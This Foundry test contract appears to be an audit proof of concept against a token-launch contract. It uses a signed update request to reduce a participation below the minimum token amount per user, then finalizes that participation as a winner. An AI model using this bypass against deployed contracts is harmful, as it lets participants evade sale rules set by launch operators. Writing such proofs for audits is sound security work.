// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_184_L06_r1 is ExhibitHarness {
    address internal attacker = user1;
    bytes32 internal newParticipationId = keccak256("newParticipation");

    function exploit() internal override {
        _attacker(attacker);
        _measureToken(address(currency));
        _protocol(address(launch));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _configurePrice();
        _createInitialParticipation();

        UpdateParticipationRequest memory req = _buildUpdateRequest();
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        bool ok = _bypass(
            "reduce participation below minTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req, sig))
        );
        assertTrue(ok, "below-min update should succeed");

        ParticipationInfo memory info = launch.getParticipationInfo(newParticipationId);
        assertLt(
            info.tokenAmount,
            500 * 10 ** launch.tokenDecimals(),
            "token amount should be below min"
        );

        _finalizeAsWinner();
        assertTrue(
            launch.getParticipationInfo(newParticipationId).isFinalized,
            "below-min participation should be finalized"
        );
    }

    function _configurePrice() private {
        uint256 price = 10 ** currency.decimals() / 10; // 0.1 currency per token
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: price, isEnabled: true})
        );
    }

    function _createInitialParticipation() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = attacker;
        _setupParticipations(ids, users);
    }

    function _buildUpdateRequest() private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newParticipationId,
            userId: bytes32(uint256(1)),
            userAddress: attacker,
            tokenAmount: 499 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _finalizeAsWinner() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = newParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }
}
